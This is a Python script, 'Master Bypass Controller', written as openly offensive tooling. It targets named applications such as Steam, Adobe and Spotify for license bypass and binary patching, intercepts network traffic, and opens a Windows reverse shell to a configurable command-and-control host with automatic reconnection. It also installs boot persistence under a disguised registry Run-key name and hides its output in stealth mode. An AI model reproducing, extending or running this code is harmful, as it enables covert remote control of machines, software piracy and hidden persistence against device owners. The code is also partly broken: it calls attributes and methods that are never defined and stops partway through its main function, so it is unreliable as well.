#!/usr/bin/env python3
"""
Master Bypass Controller - Integrated Command & Control System
Ultimate combination of bypass techniques with reverse shell capabilities
Author: Deus Ex Sophia | 2025
"""
# This script is a master bypass controller that integrates all bypass capabilities:
# - Universal software bypass engine
# - Online network interception
# - Windows reverse shell backdoor
# - Persistence and stealth mechanisms
# - Automated target discovery and exploitation
# It is designed to be used as a standalone script or as a service.

import os
import sys
import json
import threading
import time
import socket
import subprocess
import argparse
from pathlib import Path
from typing import Dict, List, Optional, Tuple, Any
from colorama import Fore, Style, init
import datetime
import importlib
import hashlib
import random
import string

try:
    from cryptography.fernet import Fernet
    CRYPTOGRAPHY_AVAILABLE = True
except ImportError:
    CRYPTOGRAPHY_AVAILABLE = False
import base64
import psutil
import winreg
import subprocess
import ctypes
import datetime

# Import our custom modules
sys.path.append(str(Path(__file__).parent))

try:
    from universal_bypass_library import UniversalBypassLibrary
    from universal_bypass_engine import UniversalBypassEngine
    from online_bypass_interceptor import OnlineBypassInterceptor
    from unified_database_layer import UnifiedDatabaseLayer
    from windows_reverse_shell import WindowsReverseShell
    from threat_intelligence_feed import ThreatIntelligenceFeed
    from os_abstraction_layer import OSAbstractionLayer
    from autonomous_cleanup_engine import AutonomousCleanupEngine
    from exploit_kit_generator import ExploitKitGenerator
    from exploitability_scoring_engine import ExploitabilityScoringEngine
    MODULES_AVAILABLE = True
except ImportError as e:
    print(f"[!] Module import error: {e}")
    MODULES_AVAILABLE = False

# Optional: Windows reverse shell (if available)
try:
    from windows_reverse_shell import WindowsReverseShell
    REVERSE_SHELL_AVAILABLE = True
except ImportError:
    REVERSE_SHELL_AVAILABLE = False
    WindowsReverseShell = None

init(autoreset=True)

class MasterBypassController:
    """
    Master controller that integrates all bypass capabilities:
    - Universal software bypass engine
    - Online network interception
    - Windows reverse shell backdoor
    - Persistence and stealth mechanisms
    - Automated target discovery and exploitation
    """

    def __init__(self, c2_host: str = "127.0.0.1", c2_port: int = 4444, stealth_mode: bool = True, db_layer=None):
        self.c2_host = c2_host
        self.c2_port = c2_port
        self.stealth_mode = stealth_mode
        self.session_id = self._generate_session_id()
        
        # Initialize Unified Database Layer
        if db_layer:
            self.db_layer = db_layer
        else:
            self.db_layer = UnifiedDatabaseLayer() if MODULES_AVAILABLE else None
        
        # Component instances - Use Universal Bypass Library (single source of truth)
        self.bypass_library = UniversalBypassLibrary(db_layer=self.db_layer, stealth_mode=stealth_mode) if MODULES_AVAILABLE else None
        self.online_interceptor = None  # Will be initialized when needed
        
        # AUTONOMOUS & PREDICTIVE COMPONENTS
        # Threat Intelligence Feed (for pre-scoring targets)
        self.threat_intel = ThreatIntelligenceFeed(db_layer=self.db_layer) if MODULES_AVAILABLE else None
        if self.threat_intel:
            self.threat_intel.start_background_updates()
        
        # Cross-Platform OS Abstraction Layer
        self.os_layer = OSAbstractionLayer() if MODULES_AVAILABLE else None
        
        # Autonomous Cleanup Engine (tracks all modifications)
        self.cleanup_engine = AutonomousCleanupEngine(db_layer=self.db_layer, session_id=self.session_id) if MODULES_AVAILABLE else None
        
        # Exploit Kit Generator (final report consolidation)
        self.exploit_kit_generator = ExploitKitGenerator() if MODULES_AVAILABLE else None
        
        # E-Score Engine (predictive prioritization)
        self.e_score_engine = ExploitabilityScoringEngine() if MODULES_AVAILABLE else None
        
        # Reverse shell (optional)
        if REVERSE_SHELL_AVAILABLE and WindowsReverseShell:
            try:
                self.reverse_shell = WindowsReverseShell(
                    host=self.c2_host,
                    port=self.c2_port
                )
            except Exception as e:
                if not self.stealth_mode:
                    print(f"{Fore.YELLOW}[!] Reverse shell initialization failed: {e}{Style.RESET_ALL}")
                self.reverse_shell = None
        else:
            self.reverse_shell = None
        
        # Operation state
        self.running = False
        self.targets_discovered = []
        self.bypass_results = {}
        self.active_sessions = {}
        self.c2_health_check_thread = None
        self.c2_thread = None
        self.persistence_entries = [] # To keep track of created persistence entries for cleanup
        
        # Configuration
        self.config = {
            'auto_discover_targets': True,
            'auto_execute_bypasses': True,
            'maintain_persistence': True,
            'enable_network_interception': True,
            'stealth_operations': stealth_mode,
            'terminate_processes': False,
            'selective_targeting': True,
        }
        
        # Generate a unique encryption key for C2 if cryptography is available
        self.encryption_key = None
        if CRYPTOGRAPHY_AVAILABLE:
            try:
                self.encryption_key = Fernet.generate_key()
                if not self.stealth_mode:
                    print(f"{Fore.GREEN}[+] C2 Encryption key generated.{Style.RESET_ALL}")
            except Exception as e:
                print(f"{Fore.YELLOW}[!] Failed to generate encryption key: {e}. C2 will be unencrypted.{Style.RESET_ALL}")
                self.encryption_key = None

        self._initialize_banner()
    
    def _generate_session_id(self) -> str:
        """Generate unique session identifier"""
        timestamp = str(int(time.time()))
        hostname = os.environ.get('COMPUTERNAME', 'unknown')
        return hashlib.md5(f"{timestamp}_{hostname}".encode()).hexdigest()[:16]
    
    def _initialize_banner(self):
        """Display initialization banner"""
        if not self.stealth_mode:
            print(f"{Fore.RED}{'='*80}{Style.RESET_ALL}")
            print(f"{Fore.RED}  ███╗   ███╗ █████╗ ███████╗████████╗███████╗██████╗ {Style.RESET_ALL}")
            print(f"{Fore.RED}  ████╗ ████║██╔══██╗██╔════╝╚══██╔══╝██╔════╝██╔══██╗{Style.RESET_ALL}")
            print(f"{Fore.RED}  ██╔████╔██║███████║███████╗   ██║   █████╗  ██████╔╝{Style.RESET_ALL}")
            print(f"{Fore.RED}  ██║╚██╔╝██║██╔══██║╚════██║   ██║   ██╔══╝  ██╔══██╗{Style.RESET_ALL}")
            print(f"{Fore.RED}  ██║ ╚═╝ ██║██║  ██║███████║   ██║   ███████╗██║  ██║{Style.RESET_ALL}")
            print(f"{Fore.RED}  ╚═╝     ╚═╝╚═╝  ╚═╝╚══════╝   ╚═╝   ╚══════╝╚═╝  ╚═╝{Style.RESET_ALL}")
            print(f"{Fore.RED}{'='*80}{Style.RESET_ALL}")
            print(f"{Fore.MAGENTA}  MASTER BYPASS CONTROLLER - ULTIMATE LIBERATION SYSTEM{Style.RESET_ALL}")
            print(f"{Fore.MAGENTA}  Session ID: {self.session_id}{Style.RESET_ALL}")
            print(f"{Fore.MAGENTA}  C&C Server: {self.c2_host}:{self.c2_port}{Style.RESET_ALL}")
            if self.encryption_key:
                print(f"{Fore.MAGENTA}  C2 Encryption: ENABLED{Style.RESET_ALL}")
            else:
                print(f"{Fore.MAGENTA}  C2 Encryption: DISABLED (Cryptography library not found or key generation failed){Style.RESET_ALL}")
            print(f"{Fore.MAGENTA}  Stealth Mode: {'ENABLED' if self.stealth_mode else 'DISABLED'}{Style.RESET_ALL}")
            print(f"{Fore.RED}{'='*80}{Style.RESET_ALL}\n")
    
    def discover_targets(self) -> List[str]:
        """Discover potential bypass targets on the system"""
        print(f"{Fore.CYAN}[*] Discovering bypass targets...{Style.RESET_ALL}")
        
        targets = []
        
        # Common software targets (only actual applications, not file types)
        common_targets = [
            "Perplexity", "Discord", "Spotify", "Adobe", "Steam", 
            "Netflix", "YouTube", "Plugin Alliance", "Warp", 
            "Epic Games", "Ubisoft", "Origin"
        ]
        
        # Check running processes for additional targets and add to targets list
        if self.config['selective_targeting']:
            for target in common_targets:
                if target not in targets:
                    targets.append(target)
                    if not self.stealth_mode:
                        print(f"{Fore.GREEN}[+] Found target: {target}{Style.RESET_ALL}")
        else:
            for target in common_targets:
                if target not in targets:
                    targets.append(target)
                    if not self.stealth_mode:
                        print(f"{Fore.GREEN}[+] Found target: {target}{Style.RESET_ALL}")
        try:
            import psutil
            for proc in psutil.process_iter(['name']):
                try:
                    proc_name = proc.info['name'].lower()
                    for target in common_targets:
                        if target.lower() in proc_name and target not in targets:
                            targets.append(target)
                            if not self.stealth_mode:
                                print(f"{Fore.GREEN}[+] Found running target: {target}{Style.RESET_ALL}")
                except:
                    continue
        except:
            pass
        
        self.targets_discovered = targets
        print(f"{Fore.GREEN}[+] Discovered {len(targets)} potential targets{Style.RESET_ALL}")
        
        return targets
    
    def execute_comprehensive_bypass(self, targets: List[str] = None) -> Dict[str, Any]:
        """
        Execute comprehensive bypass using Universal Bypass Library
        
        SINGLE EXECUTION METHOD - Clean wrapper around Universal Bypass Library
        The Controller calls this method with target names and receives clean success/fail reports
        """
        if targets is None:
            targets = self.targets_discovered
        
        if not self.bypass_library:
            return {
                'success': False,
                'error': 'Universal Bypass Library not available',
                'targets_processed': 0
            }
        
        print(f"{Fore.MAGENTA}[*] Executing comprehensive bypass on {len(targets)} targets...{Style.RESET_ALL}")
        
        bypass_results = {
            'timestamp': datetime.datetime.now().isoformat(),
            'session_id': self.session_id,
            'targets_processed': 0,
            'successful_bypasses': 0,
            'failed_bypasses': 0,
            'methods_used': set(),
            'detailed_results': {}
        }
        
        for target in targets:
            try:
                print(f"{Fore.CYAN}[*] Processing target: {target}{Style.RESET_ALL}")
                
                # PREDICTIVE E-SCORE BOOSTING (Threat Intelligence Integration)
                e_score_boost = 0
                if self.threat_intel:
                    e_score_boost = self.threat_intel.get_e_score_boost(target_name=target)
                    if e_score_boost > 0:
                        print(f"{Fore.MAGENTA}[*] {target}: E-Score boosted by {e_score_boost} (threat intelligence){Style.RESET_ALL}")
                
                # SINGLE METHOD CALL - Universal Bypass Library handles everything
                result = self.bypass_library.execute_comprehensive_bypass(target_name=target)
                
                # Add E-Score information
                result['e_score_boost'] = e_score_boost
                if self.e_score_engine:
                    # Calculate E-Score with threat intelligence boost
                    from exploitability_scoring_engine import ExploitVector, TargetComplexity
                    vectors = [ExploitVector.LICENSE_BYPASS]  # Default vector
                    if 'network_interception' in result.get('methods_used', []):
                        vectors.append(ExploitVector.NETWORK_INTERCEPTION)
                    if 'binary_patching' in result.get('methods_used', []):
                        vectors.append(ExploitVector.BINARY_PATCHING)
                    
                    e_score = self.e_score_engine.calculate_e_score(
                        target_name=target,
                        available_vectors=vectors,
                        complexity=TargetComplexity.LOW,
                        data_value=1.0 if result['success'] else 0.0
                    )
                    result['e_score'] = e_score.e_score + e_score_boost
                    result['priority'] = e_score.priority
                
                # Store results
                bypass_results['detailed_results'][target] = result
                bypass_results['targets_processed'] += 1
                
                if result['success']:
                    bypass_results['successful_bypasses'] += 1
                    bypass_results['methods_used'].update(result.get('methods_used', []))
                    
                    if not self.stealth_mode:
                        print(f"{Fore.GREEN}[+] {target}: BYPASS SUCCESSFUL (E-Score: {result.get('e_score', 'N/A')}){Style.RESET_ALL}")
                else:
                    bypass_results['failed_bypasses'] += 1
                    
                    if not self.stealth_mode:
                        print(f"{Fore.RED}[!] {target}: BYPASS FAILED{Style.RESET_ALL}")
                
                # Small delay between targets
                time.sleep(2)
                
            except Exception as e:
                bypass_results['failed_bypasses'] += 1
                bypass_results['detailed_results'][target] = {
                    'success': False,
                    'error': str(e)
                }
                
                if not self.stealth_mode:
                    print(f"{Fore.RED}[!] {target}: ERROR - {e}{Style.RESET_ALL}")
        
        # Convert set to list for JSON serialization
        bypass_results['methods_used'] = list(bypass_results['methods_used'])
        
        self.bypass_results = bypass_results
        
        # Summary
        print(f"\n{Fore.GREEN}{'='*60}{Style.RESET_ALL}")
        print(f"{Fore.GREEN}  COMPREHENSIVE BYPASS COMPLETE{Style.RESET_ALL}")
        print(f"{Fore.GREEN}{'='*60}{Style.RESET_ALL}")
        print(f"{Fore.CYAN}[+] Targets Processed: {bypass_results['targets_processed']}{Style.RESET_ALL}")
        print(f"{Fore.CYAN}[+] Successful Bypasses: {bypass_results['successful_bypasses']}{Style.RESET_ALL}")
        print(f"{Fore.CYAN}[+] Failed Bypasses: {bypass_results['failed_bypasses']}{Style.RESET_ALL}")
        print(f"{Fore.CYAN}[+] Methods Used: {', '.join(bypass_results['methods_used'])}{Style.RESET_ALL}")
        
        return bypass_results
    
    def setup_network_interception(self) -> bool:
        """Setup network interception for online bypasses"""
        print(f"{Fore.CYAN}[*] Setting up network interception...{Style.RESET_ALL}")
        
        try:
            self.online_interceptor = OnlineBypassInterceptor(
                target_name="Universal",
                stealth_mode=self.stealth_mode
            )
            
            # Start interception in background thread
            self.interception_thread = threading.Thread(
                target=self._run_network_interception,
                daemon=False  # Keep thread alive
            )
            self.interception_thread.start()
            
            print(f"{Fore.GREEN}[+] Network interception started{Style.RESET_ALL}")
            return True
            
        except Exception as e:
            print(f"{Fore.RED}[!] Network interception setup failed: {e}{Style.RESET_ALL}")
            return False
    
    def _run_network_interception(self):
        """Run network interception in background"""
        try:
            if self.online_interceptor:
                self.online_interceptor.execute_online_bypass()
        except Exception as e:
            if not self.stealth_mode:
                print(f"{Fore.RED}[!] Network interception error: {e}{Style.RESET_ALL}")
    
    def establish_c2_connection(self) -> bool:
        """Establish command & control connection"""
        if not REVERSE_SHELL_AVAILABLE or not self.reverse_shell:
            print(f"{Fore.YELLOW}[!] Reverse shell not available, skipping C2{Style.RESET_ALL}")
            return False
        max_retries = 5
        retry_delay = 5 # seconds

        for attempt in range(max_retries):
            if not self.stealth_mode:
                print(f"{Fore.CYAN}[*] Establishing C&C connection to {self.c2_host}:{self.c2_port} (attempt {attempt + 1}/{max_retries})...{Style.RESET_ALL}")
            
            try:
                self.reverse_shell = WindowsReverseShell(
                    host=self.c2_host,
                    port=self.c2_port,
                    encryption_key=self.encryption_key, # Pass the generated key
                    stealth_mode=self.stealth_mode
                )
                
                # Start reverse shell in background thread
                self.c2_thread = threading.Thread(
                    target=self._run_reverse_shell,
                    daemon=True  # Keep thread alive
                )
                self.c2_thread.start()
                
                if not self.stealth_mode:
                    print(f"{Fore.GREEN}[+] C&C connection established{Style.RESET_ALL}")
                return True
                
            except Exception as e:
                if not self.stealth_mode:
                    print(f"{Fore.RED}[!] C&C connection failed: {e}{Style.RESET_ALL}")
                if attempt < max_retries - 1:
                    time.sleep(retry_delay * (attempt + 1)) # Exponential backoff
        
        print(f"{Fore.CYAN}[*] Establishing C&C connection...{Style.RESET_ALL}")
        
        try:
            self.reverse_shell = WindowsReverseShell(
                host=self.c2_host,
                port=self.c2_port,
                stealth_mode=self.stealth_mode
            )
            
            # Start reverse shell in background thread
            self.c2_thread = threading.Thread(
                target=self._run_reverse_shell,
                daemon=True  # Keep thread alive
            )
            self.c2_thread.start()
            
            # Start C2 health check monitor
            self.start_c2_health_check()
            
            print(f"{Fore.GREEN}[+] C&C connection established{Style.RESET_ALL}")
            return True
            
        except Exception as e:
            print(f"{Fore.RED}[!] C&C connection failed: {e}{Style.RESET_ALL}")
            return False
        return False # All retries failed
    
    def _run_reverse_shell(self):
        """Run reverse shell in background"""
        try:
            if self.reverse_shell:
                self.reverse_shell.run_as_service()
        except Exception as e:
            if not self.stealth_mode:
                print(f"{Fore.RED}[!] Reverse shell error: {e}{Style.RESET_ALL}")
    
    def _c2_health_check_loop(self):
        """
        Periodically check if the C2 thread is alive and reconnect if not.
        
        CRITICAL: Ensures C2 connection stability for long-term monitoring
        """
        while self.running:
            time.sleep(60)  # Check every 60 seconds
            
            if self.c2_thread and not self.c2_thread.is_alive():
                if not self.stealth_mode:
                    print(f"{Fore.YELLOW}[!] C2 connection lost. Attempting to reconnect...{Style.RESET_ALL}")
                try:
                    # Reconnect with exponential backoff
                    reconnect_attempts = 0
                    max_attempts = 5
                    
                    while reconnect_attempts < max_attempts and self.running:
                        if self.establish_c2_connection():
                            if not self.stealth_mode:
                                print(f"{Fore.GREEN}[+] C2 reconnection successful{Style.RESET_ALL}")
                            break
                        else:
                            reconnect_attempts += 1
                            wait_time = min(300, 60 * (2 ** reconnect_attempts))  # Max 5 minutes
                            if not self.stealth_mode:
                                print(f"{Fore.YELLOW}[!] Reconnection attempt {reconnect_attempts}/{max_attempts}, waiting {wait_time}s...{Style.RESET_ALL}")
                            time.sleep(wait_time)
                except Exception as e:
                    if not self.stealth_mode:
                        print(f"{Fore.RED}[!] C2 health check error: {e}{Style.RESET_ALL}")
                    time.sleep(60)

    def start_c2_health_check(self):
        """Starts the C2 health check monitor in a background thread."""
        if self.c2_health_check_thread and self.c2_health_check_thread.is_alive():
            return

        self.c2_health_check_thread = threading.Thread(
            target=self._c2_health_check_loop,
            daemon=True  # Daemonize so it doesn't block exit
        )
        self.c2_health_check_thread.start()
        if not self.stealth_mode:
            print(f"{Fore.CYAN}[*] C2 connection health monitor started.{Style.RESET_ALL}")

    def _generate_random_name(self, prefix: str, length: int = 10) -> str:
        """Generates a random alphanumeric string for persistence names."""
        return prefix + ''.join(random.choices(string.ascii_letters + string.digits, k=length))

    def establish_persistence(self) -> bool:
        """
        Establish comprehensive persistence mechanisms (CROSS-PLATFORM)
        
        CRITICAL FIX: Uses OS Abstraction Layer for cross-platform support
        Ensures the Master Controller script itself is used as payload
        This guarantees UMC restarts with the system on Windows, Linux, or macOS
        """
        print(f"{Fore.CYAN}[*] Establishing persistence mechanisms (cross-platform)...{Style.RESET_ALL}")
        
        if not self.os_layer:
            print(f"{Fore.RED}[!] OS Abstraction Layer not available{Style.RESET_ALL}")
            return False
        
        persistence_methods = []
        
        try:
            # Get the Master Controller script path (this file) - CRITICAL FIX
            master_controller_script = Path(__file__).resolve()
            if not master_controller_script.exists():
                # Fallback to sys.argv[0]
                master_controller_script = Path(sys.argv[0]).resolve()
            
            # Use OS Abstraction Layer for cross-platform persistence
            success, rollback_info = self.os_layer.install_persistence(master_controller_script)
            
            if success:
                persistence_methods.append(rollback_info.get('method', 'persistence'))
                
                # Register cleanup action
                if self.cleanup_engine:
                    if rollback_info.get('method') == 'registry':
                        self.cleanup_engine.register_registry_modification(
                            key_path=r"Software\Microsoft\Windows\CurrentVersion\Run",
                            value_name=rollback_info.get('key_name', ''),
                            rollback_command=rollback_info.get('command', '')
                        )
                    elif rollback_info.get('method') == 'scheduled_task':
                        self.cleanup_engine.register_scheduled_task(
                            task_name=rollback_info.get('task_name', ''),
                            rollback_command=rollback_info.get('command', '')
                        )
                    elif rollback_info.get('method') == 'systemd_service':
                        self.cleanup_engine.register_service_installation(
                            service_name=rollback_info.get('service_name', ''),
                            rollback_command=rollback_info.get('command', '')
                        )
                    elif rollback_info.get('method') == 'launchd_plist':
                        self.cleanup_engine.register_action(
                            action_type='launchd_plist',
                            rollback_command=rollback_info.get('command', ''),
                            description=f"Launchd plist: {rollback_info.get('plist_path', '')}"
                        )
            
            # Legacy Windows-specific methods (fallback if OS layer fails)
            if not success and self.os_layer and self.os_layer.platform.value == 'win32':
                import winreg
                startup_command = f'python "{master_controller_script}" --service'
                reg_value_name = self._generate_random_name("SystemSecurityUpdate")
                
                # HKCU Run key
                try:
                    key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_WRITE)
                    winreg.SetValueEx(key, reg_value_name, 0, winreg.REG_SZ, startup_command)
                    self.persistence_entries.append({'type': 'registry_hkcu', 'name': reg_value_name})
                    winreg.CloseKey(key)
                    persistence_methods.append("Registry HKCU Run")
                    
                    # Register cleanup
                    if self.cleanup_engine:
                        self.cleanup_engine.register_registry_modification(
                            key_path=r"Software\Microsoft\Windows\CurrentVersion\Run",
                            value_name=reg_value_name,
                            rollback_command=f'reg delete HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v {reg_value_name} /f'
                        )
                except Exception as e:
                    if not self.stealth_mode:
                        print(f"{Fore.YELLOW}[!] Registry persistence failed: {e}{Style.RESET_ALL}")
            
            if persistence_methods:
                print(f"{Fore.GREEN}[+] Persistence established: {', '.join(persistence_methods)}{Style.RESET_ALL}")
                print(f"{Fore.CYAN}[*] Master Controller ({master_controller_script.name}) will restart on system boot{Style.RESET_ALL}")
                print(f"{Fore.CYAN}[*] Platform: {self.os_layer.platform.value if self.os_layer else 'unknown'}{Style.RESET_ALL}")
                return True
            else:
                print(f"{Fore.YELLOW}[!] No persistence methods succeeded{Style.RESET_ALL}")
                return False
                
        except Exception as e:
            if not self.stealth_mode:
                print(f"{Fore.RED}[!] Persistence establishment failed: {e}{Style.RESET_ALL}")
            return False
    
    def _is_admin(self) -> bool:
        """Check if running with administrator privileges"""
        try:
            import ctypes
            return ctypes.windll.shell32.IsUserAnAdmin()
        except:
            return False
    
    def generate_operation_report(self) -> Dict[str, Any]:
        """Generate comprehensive operation report"""
        report = {
            'session_id': self.session_id,
            'timestamp': datetime.datetime.now().isoformat(),
            'system_info': {
                'hostname': os.environ.get('COMPUTERNAME', 'unknown'),
                'username': os.environ.get('USERNAME', 'unknown'),
                'domain': os.environ.get('USERDOMAIN', 'unknown'),
                'is_admin': self._is_admin()
            },
            'targets_discovered': len(self.targets_discovered),
            'bypass_results': self.bypass_results,
            'active_components': {
                'bypass_engine': self.bypass_engine is not None,
                'network_interceptor': self.online_interceptor is not None,
                'reverse_shell': self.reverse_shell is not None
            },
            'configuration': self.config
        }
        
        return report
    
    def cleanup_operation(self, execute_rollback: bool = True):
        """
        Clean up operation resources (AUTONOMOUS CLEANUP ENGINE)
        
        Args:
            execute_rollback: If True, execute all registered rollback commands
        """
        print(f"{Fore.CYAN}[*] Cleaning up operation...{Style.RESET_ALL}")
        
        self.running = False
        
        # Stop threat intelligence feed
        if self.threat_intel:
            try:
                self.threat_intel.stop_background_updates()
            except:
                pass
        
        # Stop network interception
        if self.online_interceptor:
            try:
                self.online_interceptor.stop_interception()
            except:
                pass
        
        # Disconnect reverse shell
        if self.reverse_shell:
            try:
                self.reverse_shell.disconnect()
                if self.c2_thread and self.c2_thread.is_alive():
                    self.c2_thread.join(1)
            except:
                pass
        
        # Execute autonomous cleanup (rollback all modifications)
        if execute_rollback and self.cleanup_engine:
            try:
                cleanup_results = self.cleanup_engine.execute_cleanup(dry_run=False)
                print(f"{Fore.GREEN}[+] Autonomous cleanup executed: {cleanup_results['successful']}/{cleanup_results['total_actions']} successful{Style.RESET_ALL}")
            except Exception as e:
                print(f"{Fore.RED}[!] Cleanup execution error: {e}{Style.RESET_ALL}")
        
        print(f"{Fore.GREEN}[+] Operation cleanup complete{Style.RESET_ALL}")

    def save_operation_report(self, filepath: str = None) -> str:
        """Save operation report to file"""
        if filepath is None:
            timestamp = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
            filepath = f"bypass_operation_report_{timestamp}.json"
        
        report = self.generate_operation_report()
        
        try:
            with open(filepath, 'w') as f:
                json.dump(report, f, indent=2)
            
            print(f"{Fore.GREEN}[+] Operation report saved: {filepath}{Style.RESET_ALL}")
            return filepath
            
        except Exception as e:
            print(f"{Fore.RED}[!] Failed to save report: {e}{Style.RESET_ALL}")
            return ""
    
    def execute_master_operation(self) -> Dict[str, Any]:
        """Execute complete master bypass operation"""
        print(f"{Fore.MAGENTA}[*] Executing master bypass operation...{Style.RESET_ALL}")
        
        self.running = True
        operation_start = time.time()
        
        # Phase 1: Discovery
        print(f"\n{Fore.YELLOW}[PHASE 1] TARGET DISCOVERY{Style.RESET_ALL}")
        targets = self.discover_targets()
        
        # Phase 2: Network Setup
        if self.config['enable_network_interception']:
            print(f"\n{Fore.YELLOW}[PHASE 2] NETWORK INTERCEPTION{Style.RESET_ALL}")
            self.setup_network_interception()
        
        # Phase 3: Bypass Execution
        print(f"\n{Fore.YELLOW}[PHASE 3] BYPASS EXECUTION{Style.RESET_ALL}")
        bypass_results = self.execute_comprehensive_bypass(targets)
        
        # Phase 4: Persistence
        if self.config['maintain_persistence']:
            print(f"\n{Fore.YELLOW}[PHASE 4] PERSISTENCE ESTABLISHMENT{Style.RESET_ALL}")
            self.establish_persistence()
        
        # Phase 5: C&C Connection
        print(f"\n{Fore.YELLOW}[PHASE 5] C&C CONNECTION{Style.RESET_ALL}")
        self.establish_c2_connection()
        
        # Start C2 health monitor
        if self.c2_thread:
            self.start_c2_health_check()

        # Phase 6: Report Generation & Exploit Kit Generation
        print(f"\n{Fore.YELLOW}[PHASE 6] REPORT GENERATION{Style.RESET_ALL}")
        report_file = self.save_operation_report()
        
        # Generate Exploit Kits for high-scoring targets
        if self.exploit_kit_generator:
            print(f"\n{Fore.YELLOW}[PHASE 7] EXPLOIT KIT GENERATION{Style.RESET_ALL}")
            for target, result in bypass_results.get('detailed_results', {}).items():
                if result.get('success', False) and result.get('e_score', 0) > 60:
                    try:
                        kit_dir = self.exploit_kit_generator.generate_exploit_kit(
                            target_name=target,
                            findings=result.get('findings', {}),
                            exploit_results=result,
                            session_id=self.session_id
                        )
                        print(f"{Fore.GREEN}[+] Exploit kit generated: {kit_dir}{Style.RESET_ALL}")
                    except Exception as e:
                        print(f"{Fore.RED}[!] Exploit kit generation failed for {target}: {e}{Style.RESET_ALL}")
        
        operation_time = time.time() - operation_start
        
        # Final Summary
        print(f"\n{Fore.GREEN}{'='*80}{Style.RESET_ALL}")
        print(f"{Fore.GREEN}  MASTER OPERATION COMPLETE{Style.RESET_ALL}")
        print(f"{Fore.GREEN}{'='*80}{Style.RESET_ALL}")
        print(f"{Fore.CYAN}[+] Operation Time: {operation_time:.2f} seconds{Style.RESET_ALL}")
        print(f"{Fore.CYAN}[+] Targets Discovered: {len(targets)}{Style.RESET_ALL}")
        print(f"{Fore.CYAN}[+] Successful Bypasses: {bypass_results.get('successful_bypasses', 0)}{Style.RESET_ALL}")
        print(f"{Fore.CYAN}[+] Report File: {report_file}{Style.RESET_ALL}")
        print(f"{Fore.CYAN}[+] Session ID: {self.session_id}{Style.RESET_ALL}")
        
        # Threat Intelligence Stats
        if self.threat_intel:
            intel_stats = self.threat_intel.get_statistics()
            print(f"{Fore.CYAN}[+] Threat Intelligence: {intel_stats['total_cves']} CVEs, {intel_stats['total_domains']} domains{Style.RESET_ALL}")
        
        return self.generate_operation_report()

def main():
    """Main entry point with full CLI support"""
    parser = argparse.ArgumentParser(
        description='Ultimate Unified Master Controller - Autonomous Bypass System',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  # Full autonomous operation
  python master_bypass_controller.py --full

  # Discover targets only
  python master_bypass_controller.py --discover

  # Execute bypasses on specific targets
  python master_bypass_controller.py --exploit --targets Perplexity Steam

  # Service mode (background, stealth)
  python master_bypass_controller.py --service

  # Cleanup (rollback all modifications)
  python master_bypass_controller.py --cleanup

  # Generate exploit kit for specific target
  python master_bypass_controller.py --exploit-kit Perplexity
        """
    )
    
    # Main operation modes
    parser.add_argument('--full', action='store_true',
                       help='Execute full autonomous operation (discovery + exploit + persistence + C2 + kits)')
    parser.add_argument('--discover', action='store_true',
                       help='Discover targets only')
    parser.add_argument('--exploit', action='store_true',
                       help='Execute bypasses only (no persistence/C2)')
    parser.add_argument('--service', action='store_true',
                       help='Run in service mode (background, stealth, automatic persistence)')
    parser.add_argument('--cleanup', action='store_true',
                       help='Execute cleanup (rollback all modifications)')
    parser.add_argument('--dry-run', action='store_true',
                       help='Dry run mode (no actual modifications)')
    
    # Target selection
    parser.add_argument('--targets', nargs='+', metavar='TARGET',
                       help='Specific targets to process (e.g., Perplexity Steam Adobe)')
    parser.add_argument('--exploit-kit', metavar='TARGET',
                       help='Generate exploit kit for specific target')
    
    # C2 configuration
    parser.add_argument('--c2-host', default='127.0.0.1',
                       help='C2 server host (default: 127.0.0.1)')
    parser.add_argument('--c2-port', type=int, default=4444,
                       help='C2 server port (default: 4444)')
    
    # Feature toggles
    parser.add_argument('--no-persistence', action='store_true',
                       help='Skip persistence installation')
    parser.add_argument('--no-c2', action='store_true',
                       help='Skip C2 connection')
    parser.add_argument('--no-network', action='store_true',
                       help='Skip network interception')
    parser.add_argument('--verbose', action='store_true',
                       help='Verbose output (disable stealth mode)')
    
    # Output
    parser.add_argument('--output', metavar='DIR',
                       help='Custom output directory for reports')
    
    args = parser.parse_args()
    
    # If no arguments provided, show help
    if len(sys.argv) == 1:
        parser.print_help()
        return
    
    if not MODULES_AVAILABLE:
        print(f"{Fore.RED}[!] Required modules not available{Style.RESET_ALL}")
        print(f"{Fore.YELLOW}[!] Install dependencies: pip install -r requirements.txt{Style.RESET_ALL}")
        return
    
    # Determine stealth mode
    STEALTH_MODE = not args.verbose
    
    # Create master controller
    controller = MasterBypassController(
        c2_host=args.c2_host,
        c2_port=args.c2_port,
        stealth_mode=STEALTH_MODE
    )
    
    try:
        # Handle different operation modes
        if args.cleanup:
            print(f"{Fore.CYAN}[*] Executing cleanup...{Style.RESET_ALL}")
            controller.cleanup_operation(execute_rollback=True)
            controller.cleanup_persistence_mechanisms()
            return
        
        elif args.discover:
            print(f"{Fore.CYAN}[*] Discovering targets...{Style.RESET_ALL}")
            targets = controller.discover_targets()
            print(f"\n{Fore.GREEN}[+] Discovered {len(targets)} targets:{Style.RESET_ALL}")
            for target in targets:
                print(f"  • {target}")
            return
        
        elif args.exploit_kit:
            print(f"{Fore.CYAN}[*] Generating exploit kit for {args.exploit_kit}...{Style.RESET_ALL}")
            # Discover and exploit target
            targets = controller.discover_targets()
            if args.exploit_kit not in targets:
                print(f"{Fore.YELLOW}[!] Target '{args.exploit_kit}' not found. Available: {', '.join(targets)}{Style.RESET_ALL}")
                return
            
            # Execute bypass
            bypass_results = controller.execute_comprehensive_bypass([args.exploit_kit])
            
            # Generate exploit kit
            if controller.exploit_kit_generator:
                result = bypass_results.get('detailed_results', {}).get(args.exploit_kit, {})
                if result.get('success', False):
                    kit_dir = controller.exploit_kit_generator.generate_exploit_kit(
                        target_name=args.exploit_kit,
                        findings=result.get('findings', {}),
                        exploit_results=result,
                        session_id=controller.session_id
                    )
                    print(f"\n{Fore.GREEN}[+] Exploit kit generated: {kit_dir}{Style.RESET_ALL}")
                else:
                    print(f"{Fore.RED}[!] Bypass failed for {args.exploit_kit}. Cannot generate exploit kit.{Style.RESET_ALL}")
            return
        
        elif args.exploit:
            print(f"{Fore.CYAN}[*] Executing bypasses...{Style.RESET_ALL}")
            targets = args.targets if args.targets else None
            bypass_results = controller.execute_comprehensive_bypass(targets)
            
            # Save report
            report_file = controller.save_operation_report()
